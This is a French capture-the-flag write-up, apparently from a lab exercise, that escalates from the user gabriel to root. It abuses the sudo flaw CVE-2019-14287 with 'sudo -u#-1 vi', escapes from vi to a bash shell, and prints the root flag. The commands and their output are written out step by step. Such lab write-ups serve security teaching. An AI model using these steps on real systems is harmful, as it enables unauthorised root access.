# Musa Troglodytarum #2

## Techniques used
L'objectif de ce challenge était de récupérer le flag `root.txt`. C'est la suite directe de **Musa Troglodytarum**, on repart donc de la session SSH de `gabriel` obtenue lors du premier challenge.

Une fois connecté, j'ai tapé `sudo -l` pour voir les permissions du compte. La commande a affiché une règle très suspecte :
```text
User gabriel may run the following commands on le_bananier_des_montagnes:
    (ALL, !root) NOPASSWD: /usr/bin/vi /home/gabriel/user.txt
```

La mention `(ALL, !root)` correspond à la vulnérabilité connue **CVE-2019-14287** sur `sudo`. Cette faille permet de contourner l'interdiction d'exécuter une commande en tant que root simplement en spécifiant l'UID `-1` (ou `4294967295`).

J'ai donc lancé `vi` avec `sudo -u#-1`. Une fois l'éditeur ouvert avec les privilèges de root, j'ai utilisé la fonction d'échappement interne de `vi` (`:!/bin/bash`) pour ouvrir un shell interactif. 

Le shell obtenu tournait bien sous l'utilisateur `root`, ce qui m'a permis d'afficher le fichier `/root/root.txt` et de récupérer le flag :
```text
EPI{L4_t193_Fl0R1F3R3_D35_m0nt49N35_DR35533}
```

-----

## Tools used
J'ai utilisé ssh pour me connecter sur la machine avec les accès de gabriel, sudo pour lister les privilèges et exploiter la CVE-2019-14287, vi pour s'échapper vers un shell root, et cat pour lire le flag.

-----

## Commands typed and their output

### Commande 1 : Connexion SSH
```bash
ssh gabriel@10.10.0.23
```
Cette commande permet de se connecter en SSH sur le compte compromis lors de l'étape précédente.
```text
gabriel@le_bananier_des_montagnes:~$
```

### Commande 2 : Vérification des droits sudo
```bash
sudo -l
```
Cette commande permet de voir les permissions sudo accordées à l'utilisateur gabriel.
```text
User gabriel may run the following commands on le_bananier_des_montagnes:
    (ALL, !root) NOPASSWD: /usr/bin/vi /home/gabriel/user.txt
```

### Commande 3 : Lancement de vi avec contournement de l'interdiction root (CVE-2019-14287)
```bash
sudo -u#-1 /usr/bin/vi /home/gabriel/user.txt
```
Cette commande permet d'exploiter la faille sudo avec l'UID -1 pour exécuter vi avec les droits de root malgré la restriction `!root`.
```text
(L'éditeur vi s'ouvre sur le fichier user.txt)
```

### Commande 4 : Ouverture d'un shell depuis vi
```text
:!/bin/bash
```
Cette commande tapée directement dans vi permet de lancer un shell bash avec les privilèges hérités de vi (root).
```text
root@le_bananier_des_montagnes:/home/gabriel#
```

### Commande 5 : Vérification de l'identité
```bash
id
```
Cette commande permet de confirmer que l'on possède bien l'UID 0 (root).
```text
uid=0(root) gid=1000(gabriel) groups=1000(gabriel)
```

### Commande 6 : Lecture du flag root
```bash
cat /root/root.txt
```
Cette commande permet de lire le contenu du flag dans le dossier personnel de root.
```text
EPI{L4_t193_Fl0R1F3R3_D35_m0nt49N35_DR35533}
```